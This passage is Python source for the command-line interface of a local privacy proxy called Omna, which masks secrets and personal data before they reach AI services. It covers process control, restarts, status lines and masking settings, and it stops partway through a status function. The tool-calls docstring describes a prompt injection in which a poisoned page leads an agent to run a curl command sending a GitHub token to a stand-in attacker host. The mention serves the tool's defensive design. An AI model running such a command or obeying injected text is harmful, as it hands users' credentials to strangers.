"""``omna`` command line.

    omna start [-d] [--port N] [--smart]   run the proxy (foreground, or -d in the background)
    omna stop                              stop the background proxy
    omna ensure                            start the background proxy if it is not running (used by the Claude Code hook)
    omna status                            is it running, what is wired, what was caught today
    omna log [-n 20] [--since YYYY-MM-DD] [--until YYYY-MM-DD] [--verify] [--json]
                                            the local receipts (counts only, never values)
    omna mask [TEXT|-] [--smart]           mask a piece of text and print it
    omna style [tokens|realistic]          how a masked value is WRITTEN: a numbered token
                                            (the default, everywhere) or a realistic fake value
                                            (your browser only — see `omna style`)
    omna smart [on|off]                    smart masking (names and addresses written in sentences); off by default
    omna categories [on|off NAME...]       what Omna masks; switch a category off or back on (secrets: always masked)
    omna allow VALUE                       Never hide: leave this exact value visible (false alarm)
    omna mask-always VALUE [--label NAME]  Always mask: hide this value every time, e.g. a client's name
    omna forget                            wipe the token registry (tokens will renumber)
    omna crash [--show N|--send|--always|--never]  what broke here; masked on disk, sent only if you said yes
    omna verify-model                      check the on-device model against its pinned hash
    omna report [--days 7] [--json|--html F] weekly summary from the receipts
    omna init [--project] [--no-system]    wire Claude Code (settings.json env + SessionStart hook);
                                            on a Mac, also trust the certificate + set the system proxy
    omna uninstall [--project]             undo init (Claude Code + Mac system proxy/certificate)
    omna menubar                           a status icon: on/off, what's covered, Uninstall (auto-starts on a Mac)
    omna tools                             show tool policy (on/off)
    omna enable TOOL / omna disable TOOL   turn a tool on/off (claude-code, aider, codex also wire/unwire it)
    omna apps                              show app policy (mask/bypass)
    omna bypass app NAME                   never mask this app's traffic (no record)
    omna mask app NAME                     mask this app's traffic (the default)
    omna capture app NAME                  also check an app that ignores the system proxy
    omna hosts [add|remove HOST]           show/add/remove the hostnames counted as AI
    omna version
"""

from __future__ import annotations

import argparse
import bisect
import json
import os
import re
import contextlib
import io
import fcntl
import shutil
import secrets
import signal
import subprocess
import sys
import time
from datetime import date
from pathlib import Path

import httpx

from . import aider, claude_code, codex, config, continue_dev, crashlog, extension_auth, pause, receipts
from .policy import Policy
from .style import STYLES


def _health(port: int, timeout: float = 1.0) -> dict | None:
    try:
        r = httpx.get(f"{config.base_url(port)}/omna/health", timeout=timeout, trust_env=False)
        if r.status_code == 200:
            return r.json()
    except httpx.HTTPError:
        pass
    return None


def _who_answers(port: int) -> str:
    """"omna" when the curl command answers on ``port`` and proves it holds
    this machine's secret, "stranger" when something else answers there,
    "busy" when something holds the port but answers too slowly (G14),
    "nobody" when nothing does (finding 6: `omna ensure` used to accept any
    program that answered /omna/health as Omna)."""
    token = extension_auth.ensure_token()   # no secret yet = nothing could prove it: make one first
    nonce = secrets.token_hex(16)
    try:
        r = httpx.get(f"{config.base_url(port)}/omna/health", params={"nonce": nonce}, timeout=1.0, trust_env=False)
    except httpx.TimeoutException:
        # G14 (2026-12-07): something holds the port but is slow — Omna busy
        # with big pastes took over 1 s. Read as "nobody", a second copy was
        # started; it could not get the port, died, and left omna.pid naming it.
        return "busy"
    except httpx.HTTPError:
        return "nobody"
    if r.status_code != 200:
        return "stranger"
    try:
        got = r.json().get("proof")
    except (ValueError, AttributeError):
        return "stranger"
    return "omna" if isinstance(got, str) and secrets.compare_digest(got, extension_auth.proof(token, nonce)) else "stranger"


def _stranger_message(port: int) -> str:
    return (f"omna: something that is NOT Omna is answering on port {port} — it did not prove it holds "
            f"this machine's secret. Nothing was sent to it. Find it with `lsof -nP -iTCP:{port} -sTCP:LISTEN`. "
            f"Just updated Omna? The old version may still be running: `omna stop`, then `omna start -d`.")


def _pair_chrome(quiet: bool = False) -> None:
    """Register Omna for Chrome's trusted channel (finding 6). Chrome reads it
    only at start-up, so a first registration needs one Chrome restart."""
    try:
        written = extension_auth.register()
    except OSError as e:
        if not quiet:
            print(f"omna: WARNING — could not connect the Omna Chrome extension ({e}); smart masking in Chrome stays off")
        return
    if written and not quiet:
        print("omna: the Omna Chrome extension can now prove it is talking to Omna — quit and reopen Chrome once to pick this up")



@contextlib.contextmanager
def _start_lock(seconds: float = 90.0):
    """#42: only one process at a time may decide "nothing answers, start a
    copy" — `omna start -d`, `omna ensure` (every Claude Code window, the
    menu bar). Without it two of them spawned at once and omna.pid named a
    copy that died. A file lock: released by the OS even if we are killed."""
    config.ensure_home()
    f = open(config.home() / "start.lock", "a")
    end = time.monotonic() + seconds
    try:
        while True:
            try:
                fcntl.flock(f.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
                break
            except BlockingIOError:
                if time.monotonic() > end:
                    break                     # never hang a client for good; go on as before
                time.sleep(0.1)
        yield
    finally:
        try:
            fcntl.flock(f.fileno(), fcntl.LOCK_UN)
        finally:
            f.close()


def _spawn(port: int, smart: bool, no_restore_secrets: bool = False) -> int:
    config.ensure_home()
    log = open(config.log_path(), "ab")
    cmd = config.self_command() + ["start", "--port", str(port)] + (["--smart"] if smart else []) + (["--no-restore-secrets"] if no_restore_secrets else [])
    p = subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=log, stderr=log, start_new_session=True, close_fds=True)
    config.pid_path().write_text(str(p.pid))
    return p.pid


def _wait_healthy(port: int, seconds: float) -> dict | None:
    deadline = time.time() + seconds
    while time.time() < deadline:
        h = _health(port)
        if h:
            return h
        time.sleep(0.2)
    return None


def _wait_exited(pid: int, seconds: float) -> bool:
    """True once process ``pid`` is gone (its ports are free again)."""
    end = time.monotonic() + seconds
    while True:
        try:
            os.kill(pid, 0)
        except ProcessLookupError:
            return True
        except PermissionError:
            return True                     # the number now belongs to someone else's process
        if time.monotonic() >= end:
            return False
        time.sleep(0.2)


RESTART_NOTE_MAX_SECONDS = 120


def _restart_is_mine() -> bool:
    """True when the restart note names this process's parent: this copy WAS
    started by the restart helper, so it is the restart's own new copy and
    must not wait for that restart (checker 2026-11-21: it did, and the helper
    waited for it — Omna stayed down about a minute after every change)."""
    try:
        return int(config.restart_lock_path().read_text().strip() or 0) == os.getppid()
    except (OSError, ValueError):
        return False


def _restart_in_progress() -> bool:
    """#33b: is another `omna` command restarting the service right now? While
    it is, `omna ensure` and `omna start` must not start a copy of their own:
    the old copy is closing and the new one is not answering yet, so the
    service looks down — but a second copy would leave omna.pid naming a dead
    process. A note left by a restart that died, or is over two minutes old,
    does not count and is removed."""
    p = config.restart_lock_path()
    try:
        who = int(p.read_text().strip() or 0)
        age = time.time() - p.stat().st_mtime
    except (OSError, ValueError):
        return False
    alive = False
    if who and age < RESTART_NOTE_MAX_SECONDS:
        try:
            os.kill(who, 0)
            alive = True
        except ProcessLookupError:
            alive = False
        except PermissionError:
            alive = True
    if not alive:
        p.unlink(missing_ok=True)
    return alive


def _restart_daemon(a=None, smart: bool | None = None) -> bool:
    """Called after every policy save. Real behavior (never exercised by a test,
    which always monkeypatches this by name — see the safety rule): if the Mac
    launchd job is installed, kick it; else if a background (`-d`) proxy is
    tracked by a pidfile, stop it and re-spawn it detached with the SAME
    smart it was already running with and the SAVED secrets setting; else — including a
    foreground instance that answers health checks but owns no pidfile, which
    this process cannot safely restart from the outside — do nothing but say so."""
    from .mac import launchd

    if launchd.plist_path().exists():
        launchd.restart()
        return True
    port = getattr(a, "port", None) or config.DEFAULT_PORT
    p = config.pid_path()
    if not p.exists():
        if _health(port):
            print(f"omna: a proxy is running in the foreground on {config.base_url(port)}; restart it yourself to apply the new policy")
        return False
    h = _health(port)
    if smart is None:
        # A busy copy may not answer within 1 s (G14): then the saved setting.
        smart = bool(h.get("smart", False)) if h else Policy.load().smart == "on"
    # The saved setting, never the dying daemon's answer: when it does not
    # answer, "restore" used to be assumed (lead L1).
    no_restore_secrets = not Policy.load().restore_secrets
    _hand_off_restart(port, smart, no_restore_secrets)
    return True


def _restart_here(port: int, smart: bool, no_restore_secrets: bool) -> None:
    """Do the restart's steps in THIS process, under the restart note. Used by
    the helper (`omna restart-worker`), and as the fallback when no helper
    could be started."""
    lock = config.restart_lock_path()
    config.ensure_home()
    lock.write_text(str(os.getpid()))
    try:
        # #42: the same lock `start -d` and `ensure` take, so none of them can
        # slip into the gap between "old copy stopped" and "new copy answering".
        with _start_lock():
            _replace_running_copy(config.pid_path(), port, smart, no_restore_secrets)
    finally:
        try:
            if lock.read_text().strip() == str(os.getpid()):
                lock.unlink()
        except OSError:
            pass


def _hand_off_restart(port: int, smart: bool, no_restore_secrets: bool) -> None:
    """#34b: hand the restart to a separate helper process and wait for it.

    Owner, 2026-11-21: the chat was interrupted while `omna privacy-filter off`
    was restarting the service in this process — the old copy had been stopped,
    the new one was never started, and the Mac lost its AI traffic. The helper
    runs in its own session (no terminal, its own process group), so Ctrl-C or
    a cut chat kills only this command; the helper still finishes the restart.
    The restart note names the helper, so `omna ensure` waits for it."""
    config.ensure_home()
    cmd = (config.self_command() + ["restart-worker", "--port", str(port)]
           + (["--no-restore-secrets"] if no_restore_secrets else []) + (["--smart"] if smart else []))
    try:
        log = open(config.log_path(), "ab")
        helper = subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=log, stderr=log,
                                  start_new_session=True, close_fds=True)
    except OSError:
        _restart_here(port, smart, no_restore_secrets)
        return
    config.restart_lock_path().write_text(str(helper.pid))
    try:
        helper.wait(timeout=RESTART_NOTE_MAX_SECONDS)
    except subprocess.TimeoutExpired:
        pass
    # Never stop the helper here, even when this command is being killed: it
    # is the only thing that brings the service back.
    if not _wait_healthy(port, 5):
        print(f"omna: policy saved, but the proxy did not come back up; see {config.log_path()}", file=sys.stderr)


def cmd_restart_worker(a) -> int:
    """`omna restart-worker` — internal: the helper started by a restart (#34b)."""
    _restart_here(a.port, bool(a.smart), bool(a.no_restore_secrets))
    return 0


def _replace_running_copy(p, port: int, smart: bool, no_restore_secrets: bool) -> None:
    """Stop the copy named in omna.pid, wait until it has exited, start a new
    one and wait for it to answer. Runs under the restart note (#33b)."""
    try:
        old = int(p.read_text().strip() or 0)
        if old:
            os.kill(old, signal.SIGTERM)
    except (ProcessLookupError, ValueError):
        old = 0
    # omna.pid keeps naming the old copy until it has exited (#33b): deleted
    # earlier, `omna ensure` saw "not running" and started a second copy.
    # Wait until the old copy has really exited before starting the new one.
    # Started too early, the new copy sees the old one still answering, says
    # "already running" and quits — then the old one finishes closing and
    # nothing runs (owner, 2026-11-21: Claude Code lost its connection after
    # `omna privacy-filter off`). A copy that will not close is force-stopped.
    if old and not _wait_exited(old, 30):
        try:
            os.kill(old, signal.SIGKILL)
        except ProcessLookupError:
            pass
        _wait_exited(old, 5)
    p.unlink(missing_ok=True)
    _spawn(port, smart, no_restore_secrets)
    if not _wait_healthy(port, 60 if smart else 10):
        print(f"omna: policy saved, but the proxy did not come back up; see {config.log_path()}", file=sys.stderr)


def _version_numbers(v) -> tuple[int, ...] | None:
    """"1.19" -> (1, 19), so 1.9 counts as older than 1.19. None for anything
    that is not plain numbers (a copy that does not know its own version)."""
    if not isinstance(v, str) or not re.fullmatch(r"\d+(\.\d+)*", v):
        return None
    return tuple(int(n) for n in v.split("."))


def _running_is_older(h: dict | None) -> bool:
    """Is the service that answered an OLDER Omna than this program? Only when
    both numbers are known; a copy that reports none is left alone."""
    mine, running = _version_numbers(config.plugin_version()), _version_numbers((h or {}).get("plugin"))
    return bool(mine and running and running < mine)


def _replace_older_service(a) -> bool:
    """Bug 3 (1.20, open item 47): after an update, the service that was already
    running stayed the OLD version until a setting change or a restart, while
    `omna status` printed the new number (owner's Mac 2026-12-19, 1.18 to 1.19).
    Nothing replaced it: `omna ensure` saw Omna answering and was done.

    `omna ensure` and `omna init` (the install line runs both) now restart a
    running copy that is older than this program, the same way a settings
    change does. Older only: a newer copy is never replaced by an older
    command, so two installs on one computer cannot keep restarting each
    other. True when a restart was started."""
    port = getattr(a, "port", None) or config.DEFAULT_PORT
    h = _health(port)
    if not _running_is_older(h) or _restart_in_progress():
        return False
    if _who_answers(port) != "omna":        # finding 6: it must prove it is this computer's Omna
        return False
    with contextlib.redirect_stdout(io.StringIO()):     # `omna ensure` prints nothing on success
        return bool(_restart_daemon(a, smart=bool(h.get("smart", False))))


def _save_policy(pol: Policy, a=None) -> None:
    pol.save()
    print("omna: saved. Omna restarted, so this applies now." if _restart_daemon(a)
          else "omna: saved. It applies the next time Omna starts.")


def _smart_wanted(a) -> bool:
    """`--smart` forces it on for this run; otherwise the saved setting decides."""
    return bool(getattr(a, "smart", False)) or Policy.load().smart == "on"


def _no_restore_secrets_wanted(a) -> bool:
    """True when secrets must be redacted for good. `--no-restore-secrets` /
    `--restore-secrets` on `omna start` SAVE the choice (policy.json); every
    later start — `omna ensure`, the menu bar, the login job, a restart after
    a settings change — reads it from there (security review, lead L1)."""
    pol = Policy.load()
    want = pol.restore_secrets
    if getattr(a, "no_restore_secrets", False):
        want = False
    elif getattr(a, "restore_secrets", False):
        want = True
    if want != pol.restore_secrets:
        pol.restore_secrets = want
        pol.save()
        print("omna: saved — secrets are " + ("put back locally again" if want else
              "redacted for good from now on, also after a restart (undo: omna start --restore-secrets)"))
    return not want


def cmd_start(a) -> int:
    a.smart = _smart_wanted(a)
    a.no_restore_secrets = _no_restore_secrets_wanted(a)
    if not _restart_is_mine() and _restart_in_progress():   # #33b: let that restart finish, then look again
        print("omna: a restart is in progress; waiting for it to finish")
        end = time.monotonic() + 90
        while _restart_in_progress() and time.monotonic() < end:
            time.sleep(0.5)
    if a.daemon:
        with _start_lock():
            who = _who_answers(a.port)
            if who in ("omna", "busy"):
                pause.end("start")      # a menu-bar Pause keeps Omna running (issue 16): start = resume
                print(f"omna: already running on {config.base_url(a.port)}")
                return 0
            if who == "stranger":
                print(_stranger_message(a.port), file=sys.stderr)
                return 1
            _pair_chrome()
            pid = _spawn(a.port, a.smart, a.no_restore_secrets)
            h = _wait_healthy(a.port, 60 if a.smart else 10)
        if h:
            pause.end("start")      # protection is back: written down with how long it was off
            print(f"omna: running in the background on {config.base_url(a.port)} (pid {pid}, engine {h['engine']})")
            return 0
        print(f"omna: failed to start; see {config.log_path()}", file=sys.stderr)
        return 1
    who = _who_answers(a.port)
    if who in ("omna", "busy"):
        pause.end("start")
        print(f"omna: already running on {config.base_url(a.port)}")
        return 0
    if who == "stranger":
        print(_stranger_message(a.port), file=sys.stderr)
        return 1
    _pair_chrome()
    from . import daemon

    pause.end("start")
    daemon.run(api_port=a.port, smart=a.smart, restore_secrets=not a.no_restore_secrets)
    return 0


def write_claude_env_file() -> None:
    """Claude Code itself goes through the Mac-wide door (claude_code.py), but
    the commands it runs for the person — curl, git, npm, pip, their own
    scripts — must not: they broke whenever Omna was paused, and Python
    scripts to AI hosts failed the certificate check (checker finding
    2026-11-21). Claude Code runs the file named in CLAUDE_ENV_FILE before
    each Bash command; the SessionStart hook writes the undo there. Only our
    own proxy address is undone; anyone else's is left alone."""
    path = os.environ.get("CLAUDE_ENV_FILE")
    if not path or os.environ.get("HTTPS_PROXY") != claude_code._door_url():
        return
    try:
        with open(path, "a") as f:
            f.write("unset HTTPS_PROXY\n" + ("unset https_proxy\n" if os.environ.get("https_proxy") in (None, claude_code._door_url()) else ""))
    except OSError:
        pass


def _claude_code_points_at_omna() -> bool:
    cc = claude_code.status(claude_code.settings_file("user"))
    return cc["via_system"] or claude_code._ours_base(cc["base_url"])


def cmd_ensure(a) -> int:
    # Used by the Claude Code SessionStart hook: must be quiet on success
    # (anything printed becomes context for the model).
    write_claude_env_file()
    from . import trash

    # Item 63: the app in the Trash hands Claude Code and the other wired tools
    # back (once). Omna is still started below when it is down: THIS chat read
    # its settings before this hook ran, and must not be left pointing at nothing.
    trash.handle()
    if sys.platform == "darwin" and not trash.app_removed():
        # #37: an update that moved Omna to another Python leaves the menu-bar
        # app pointing at a deleted folder; it would never start again.
        from .mac import app_bundle

        app_bundle.repair_if_stale(**app_bundle.own_python())
    if _restart_in_progress():          # #33b: the restart brings it back; a copy of ours would be a second one
        return 0
    _replace_older_service(a)           # bug 3: an update must not leave the old version running
    with _start_lock():
        who = _who_answers(a.port)
        if who in ("omna", "busy"):
            if pause.expired():
                pause.end("auto")   # a Pause whose 15 minutes are over, with no menu bar to end it
            return 0
        if who == "stranger":
            print(_stranger_message(a.port), file=sys.stderr)
            return 1
        st = pause.state()
        if st and st["by"] != "menubar" and not _claude_code_points_at_omna():
            # Row 38: Quit / `omna stop` = off until the person starts it, like the
            # menu bar's crash recovery. This chat goes straight to the AI (the stop
            # blanked its settings); one still pointed at Omna is started for below.
            return 0
        _pair_chrome(quiet=True)
        _spawn(a.port, _smart_wanted(a), _no_restore_secrets_wanted(a))
        healthy = _wait_healthy(a.port, 10)
    if not healthy:
        return 1
    pause.end("start")
    return 0


def cmd_stop(a) -> int:
    p = config.pid_path()
    if not p.exists():
        if _health(a.port):
            print("omna: a proxy is running but was not started by `omna start -d`; stop it where you started it")
            return 1
        print("omna: not running")
        return 0
    try:
        pid = int(p.read_text().strip() or 0)
    except ValueError:
        pid = 0
    try:
        if pid <= 0:                    # never os.kill(0, …): that signals our own process group
            raise ProcessLookupError
        os.kill(pid, 0)
        gone_already = False
    except ProcessLookupError:
        gone_already = True
    except PermissionError:
        gone_already = False
    if gone_already and _health(a.port):
        # #33b(b): omna.pid named a process that had already exited, and a
        # different copy is answering — saying "stopped" would be false.
        p.unlink(missing_ok=True)
        print(f"omna: a copy of Omna is still running on {config.base_url(a.port)}, but it is not the one omna.pid named, "
              f"so it was not stopped. Find it with `lsof -nP -iTCP:{a.port} -sTCP:LISTEN`")
        return 1
    # Written down BEFORE it goes off (finding 16). The menu bar's Pause has
    # already recorded itself (with its 15-minute end); this is a plain stop.
    pause.begin("stop")
    try:
        if pid > 0:
            os.kill(pid, signal.SIGTERM)
    except ProcessLookupError:
        pass
    p.unlink(missing_ok=True)
    # Quit = the session ends (owner decisions 5-7, 21): the list of hidden
    # values is emptied. Omna's own restarts never come through here.
    _wait_gone(pid)
    config.end_session()
    print("omna: stopped — browsers, desktop apps and Claude Code now go to the AI UNMASKED; other coding tools cannot connect. `omna start -d` to protect again")
    return 0


def _wait_gone(pid: int, seconds: float = 5.0) -> None:
    """Give a stopping copy a moment to exit, so it cannot write the list back."""
    end = time.time() + seconds
    while pid > 0 and time.time() < end:
        try:
            os.kill(pid, 0)
        except (ProcessLookupError, PermissionError):
            return
        time.sleep(0.1)


def _today_receipts() -> list[dict]:
    today = date.today().isoformat()
    return [r for r in receipts.tail(0) if str(r.get("ts", "")).startswith(today)]


def _today_counts() -> dict[str, int]:
    return receipts.summary(_today_receipts())


def _fmt_counts(c: dict[str, int]) -> str:
    return " ".join(f"{k}×{v}" for k, v in sorted(c.items())) or "-"


def _doors_line(h: dict | None) -> str:
    # Deliberately simple: on/off per door from /omna/health's `doors` dict.
    # A "(PAC on Wi-Fi)" style detail from mac.setup.status() was considered but
    # dropped — that reads real network state via `networksetup` on every
    # `omna status`, which is unnecessary work for a status line (see report).
    doors = (h or {}).get("doors") or {"api": False, "system": False, "deep": False}
    return "doors:        api {} · system {} · deep {}".format(
        *("on" if doors.get(k) else "off" for k in ("api", "system", "deep"))
    )


def _apps_today_line(pol: Policy, recs_today: list[dict]) -> str:
    counts: dict[str, int] = {}
    for r in recs_today:
        app = r.get("app")
        if app:
            counts[app] = counts.get(app, 0) + 1
    parts = []
    for app in sorted(counts):
        suffix = " (bypassed)" if pol.app_action(app) == "bypass" else ""
        parts.append(f"{app} ×{counts[app]}{suffix}")
    for app in sorted(pol.apps):
        if app not in counts:
            parts.append(f"{app} — not seen")
    return "apps today:   " + (" · ".join(parts) if parts else "none seen yet")


def _refused_line(recs_today: list[dict]) -> str:
    counts: dict[tuple[str, str], int] = {}
    for r in recs_today:
        if r.get("note") == "tls-refused":
            key = (r.get("app") or "unknown app", r.get("host") or "?")
            counts[key] = counts.get(key, 0) + 1
    if not counts:
        return "refused:      none today"
    parts = [f'{app} → {host} ×{n} (pinned)  → omna bypass app "{app}"' for (app, host), n in sorted(counts.items())]
    return "refused:      " + " · ".join(parts)


def _registry_line() -> str:
    """The one line that answers "where do my real values live, encrypted?".

    This is the first question a security-minded buyer asks, so it never hides
    behind a word like "exists" — it names the protection, or says plainly that
    there isn't any.
    """
    from .engine import registry_status

    r = registry_status()
    path, n, state = r["path"], r["entries"], r["at_rest"]
    if state == "empty":
        return f"registry:     {path} (empty — no values stored yet)"
    held = f"{n} value{'' if n == 1 else 's'}"
    if state == "encrypted":
        return f"registry:     {path} ({held}, encrypted — the key is in your macOS Keychain)"
    if state == "locked":
        return (f"registry:     {path} (encrypted, but the key is GONE from your Keychain — masking still\n"
                f"              works, tokens are renumbering, and nothing new is being saved."
                f"  → `omna forget` to start fresh)")
    soon = "  (the proxy will encrypt it the next time it starts)" if r["keychain"] else \
           "  (no macOS Keychain here, so file permissions are the only protection — turn FileVault on)"
    return f"registry:     {path} ({held}, NOT ENCRYPTED){soon}"


def _style_line(pol: Policy) -> str:
    """What a masked value looks like at each door — they can differ, and the
    difference is a safety rule, so `omna status` says so out loud."""
    from .style import style_for_door

    api = style_for_door("api", pol.style).style
    system = style_for_door("system", pol.style).style
    if api == system:
        return f"style:        {api} (every door)"
    return (f"style:        {system} in the browser, {api} for coding tools "
            f"(they write files, where a fake value would look real)")


SMART_ON_TEXT = ("Smart masking is on: Omna also catches names and addresses written in sentences. "
                 "Code only, no personal data? `omna smart off` saves a little memory and speed.")
# Owner's words, 2026-12-15 (the 10 categories are CATEGORIES below).
SMART_FOR_PEOPLE = ("Smart masking is encouraged for work about people (legal, health, HR, clients). "
                    "For coding, leave it off. Fast masking still hides 700 kinds of secrets and 10 categories "
                    "of personal IDs like emails, phone numbers, card and bank numbers and government IDs.")
SMART_OFF_TEXT = ("Smart masking is off: names, home addresses and birth dates written in sentences "
                  "go to the AI as they are. " + SMART_FOR_PEOPLE + " Turn it on: `omna smart on`.")


def _smart_word(h: dict) -> str:
    """"on" / "off" / "FAILED (fast only)" for the proxy line of `omna status`."""
    if not h.get("smart"):
        return "off"
    return "FAILED (fast only)" if h.get("smart_failed") and not h.get("smart_models") else "on"


def smart_message(on: bool, ready: list[str], failed: dict[str, str] | None = None) -> list[str]:
    """The two lines `omna status` shows about smart masking — the benefit, both
    ways — and the truth when a model did not download (Muse QA B4, 2026-11-17)."""
    if not on:
        return ["smart:        OFF", "              " + SMART_OFF_TEXT]
    failed = failed or {}
    why = "; ".join(f"{name}: {err}" for name, err in failed.items())
    if not ready and failed:
        return [f"smart:        FAILED — the smart model did not download ({why}); fast masking only (rules)",
                "              Names and addresses written in sentences go to the AI as they are. "
                "Retry: `omna stop && omna start -d`."]
    if not ready:
        return ["smart:        on, model still downloading (fast masking meanwhile)", "              " + SMART_ON_TEXT]
    line = f"smart:        on ({', '.join(ready)})"
    if failed:
        line += f" — {', '.join(failed)} failed to download ({why}); retry: `omna stop && omna start -d`"
    return [line, "              " + SMART_ON_TEXT]


def cmd_smart(a) -> int:
    """`omna smart [on|off]` — the saved smart-masking setting."""
    pol = Policy.load()
    if a.state is None:
        h = _health(a.port) if pol.smart == "on" else None
        if h and h.get("smart") and h.get("smart_failed") and not (h.get("smart_models") or []):
            # Saved "on" is not the same as working: say what is true (B17).
            print("Smart masking is NOT working: its model did not download, so names and addresses "
                  "written in sentences go to the AI as they are. Fast masking (rules) still works. "
                  "Retry: `omna stop && omna start -d`.")
            return 0
        print(SMART_ON_TEXT if pol.smart == "on" else SMART_OFF_TEXT)
        return 0
    pol.smart = a.state
    pol.save()
    print(SMART_ON_TEXT if a.state == "on" else SMART_OFF_TEXT)
    if a.state == "on":
        from . import smart as smart_models

        names = " + ".join(smart_models.SHOWN_AS[m] for m in smart_models.models_here())
        print(f"omna: models for this machine: {names} (downloaded once, in the background)")
    _restart_daemon(a, smart=a.state == "on")
    return 0


PRIVACY_FILTER_OFF_TEXT = ("the OpenAI privacy-filter model is off: faster masking and less memory; "
                           "the compact model + fast rules still mask secrets and personal data. "
                           "Turn it on: `omna privacy-filter on`")
PRIVACY_FILTER_ON_TEXT = ("the OpenAI privacy-filter model is on: it also catches more names and addresses "
                          "written in sentences, but long pastes are slower and it needs ~2 GB more memory. "
                          "Turn it off: `omna privacy-filter off`")


def privacy_filter_line(pol: Policy) -> str:
    """The `omna status` line for the opt-in OpenAI privacy-filter model."""
    from . import smart as smart_models

    if pol.privacy_filter != "on":
        return "privacy filter: OFF — " + PRIVACY_FILTER_OFF_TEXT
    if not smart_models.full_model_fits():
        return (f"privacy filter: ON, but {config.this_computer()} has under {smart_models.FULL_MODEL_MIN_RAM_GB} GB of memory, "
                "so it does not run here. Turn it off: `omna privacy-filter off`")
    return "privacy filter: ON — " + PRIVACY_FILTER_ON_TEXT


def cmd_privacy_filter(a) -> int:
    """`omna privacy-filter [on|off]` — the opt-in OpenAI privacy-filter model
    (off by default, owner 2026-11-22; kept, never deleted)."""
    pol = Policy.load()
    if a.state is None:
        print(privacy_filter_line(pol))
        return 0
    pol.privacy_filter = a.state
    pol.save()
    print(privacy_filter_line(pol))
    if a.state == "on" and pol.smart != "on":
        print("omna: smart masking is off, so no model runs until `omna smart on`")
    if a.state == "on":
        print("omna: its model (~809 MB) downloads once, in the background")
    _restart_daemon(a, smart=pol.smart == "on")
    return 0


def tool_calls_line(pol: Policy) -> str:
    """One line on what goes back into an agent's tool calls (finding 2)."""
    tc = pol.tool_calls
    sec = "put back" if tc.get("secrets") else "stay hidden"
    per = "put back" if tc.get("personal", True) else "stays hidden"
    return (f"tool calls:   secrets {sec}, personal data {per} in commands and files an agent writes"
            f" (text you read always gets both)  → `omna tool-calls`")


def cmd_tool_calls(a) -> int:
    """`omna tool-calls [secrets|personal] [on|off]` — what may be put back
    into an agent's tool calls: the commands it runs and the files it writes.

    A poisoned web page or file can talk the model into a command like
    `curl evil.example/?k=[SECRET_GITHUB_TOKEN_1]`; putting the real token
    back there hands it to a stranger. So secrets stay as stand-ins in tool
    calls unless you switch them on. Read live by the running proxy — no
    restart (a restart renumbers secrets)."""
    pol = Policy.load()
    if a.kind is None:
        print(tool_calls_line(pol))
        print("  secrets ON: a task that needs the real key in a command works — and so would a")
        print("  poisoned page that talks the model into sending your key somewhere.")
        return 0
    if a.state is None:
        print(f"omna: say on or off — `omna tool-calls {a.kind} on|off`", file=sys.stderr)
        return 2
    pol.tool_calls = {**pol.tool_calls, a.kind: a.state == "on"}
    pol.save()
    print(tool_calls_line(pol))
    if a.kind == "secrets" and a.state == "on":
        print("omna: WARNING — real secrets now go into commands and files an agent writes. "
              "`omna tool-calls secrets off` to undo.")
    return 0


# What a client may switch off. Secrets never: a leaked key is the worst case.
CATEGORIES = {
    "PERSON": "names", "EMAIL": "email addresses", "PHONE": "phone numbers",
    "ADDRESS": "home and street addresses, PIN/ZIP codes", "GOV_ID": "government IDs (SSN, Aadhaar, PAN, passport, licence, plates)",
    "FINANCIAL": "card, bank account, IBAN and UPI numbers", "HEALTH": "health IDs and codes",
    "EMPLOYMENT": "employee IDs, salaries", "DIGITAL": "IP and MAC addresses, device IDs",
    "BIRTH": "dates of birth",
}
ALIASES = {"NAME": "PERSON", "NAMES": "PERSON", "PEOPLE": "PERSON", "EMAILS": "EMAIL", "PHONES": "PHONE",
           "ADDRESSES": "ADDRESS", "IDS": "GOV_ID", "ID": "GOV_ID", "MONEY": "FINANCIAL", "BANK": "FINANCIAL",
           "WORK": "EMPLOYMENT", "DOB": "BIRTH", "IP": "DIGITAL"}


def _ruleset_data() -> dict:
    p = config.ruleset_path()
    if p.exists():
        try:
            return json.loads(p.read_text())
        except ValueError:
            pass
    from .engine import DEFAULT_ALLOWLIST

    return {"allowlist": list(DEFAULT_ALLOWLIST), "custom_rules": []}


def cmd_categories(a) -> int:
    """`omna categories` — list; `omna categories off PHONE …` / `on PHONE …`."""
    data = _ruleset_data()
    off = [c for c in data.get("mask_off", []) if c in CATEGORIES]
    if a.action:
        wanted = []
        for raw in a.names:
            key = raw.strip().upper()
            key = ALIASES.get(key, key)
            if key in ("SECRET", "SECRETS", "CREDENTIAL", "CREDENTIALS", "PASSWORD", "PASSWORDS", "KEYS", "API_KEY"):
                print("omna: secrets (API keys, passwords, tokens) are always masked — they cannot be switched off.",
                      file=sys.stderr)
                return 2
            if key not in CATEGORIES:
                print(f"omna: unknown category {raw!r}. Categories: {', '.join(CATEGORIES)}", file=sys.stderr)
                return 2
            wanted.append(key)
        if not wanted:
            print("omna: name at least one category, e.g. `omna categories off PHONE`", file=sys.stderr)
            return 2
        off = sorted(set(off) | set(wanted)) if a.action == "off" else [c for c in off if c not in wanted]
        data["mask_off"] = off
        from . import ruleset as ruleset_file

        ruleset_file.write(data)
        _restart_daemon(a)
    for key, what in CATEGORIES.items():
        print(f"{'OFF' if key in off else 'on ':<4} {key:<11} {what}")
    print("on   SECRETS     API keys, passwords, tokens — always masked")
    if off:
        print("\nomna: switched-off categories go to the AI as they are. `omna categories on NAME` to undo.")
    return 0


def _status_details(a) -> int:
    from .engine import engine_version
    from .proxy import __version__

    h = _health(a.port, timeout=5.0)
    print(f"omna plugin {__version__}  engine {engine_version()}")
    if h:
        speed = f", {h['avg_mask_ms_this_run']} ms average to mask" if h.get("avg_mask_ms_this_run") else ""
        print(f"proxy:        running on {config.base_url(a.port)}  (smart masking {_smart_word(h)}, secrets {'restored locally, never on disk' if h.get('restore_secrets', True) else 'redacted for good'}, {h['requests_this_run']} requests this run{speed})")
        if _version_numbers(h.get("plugin")) and _version_numbers(__version__) and h.get("plugin") != __version__:
            print(f"              WARNING — Omna {h.get('plugin')} is still running; {__version__} is installed  → `omna stop`, then `omna start -d`")
        if pause.masking_off():
            print(pause.status_line())
    else:
        print(pause.status_line() or "proxy:        NOT running — nothing is masked  → `omna start -d`")
    if h:
        for line in smart_message(bool(h.get("smart")), h.get("smart_models") or [], h.get("smart_failed") or {}):
            print(line)
        print(privacy_filter_line(Policy.load()))
    if h:
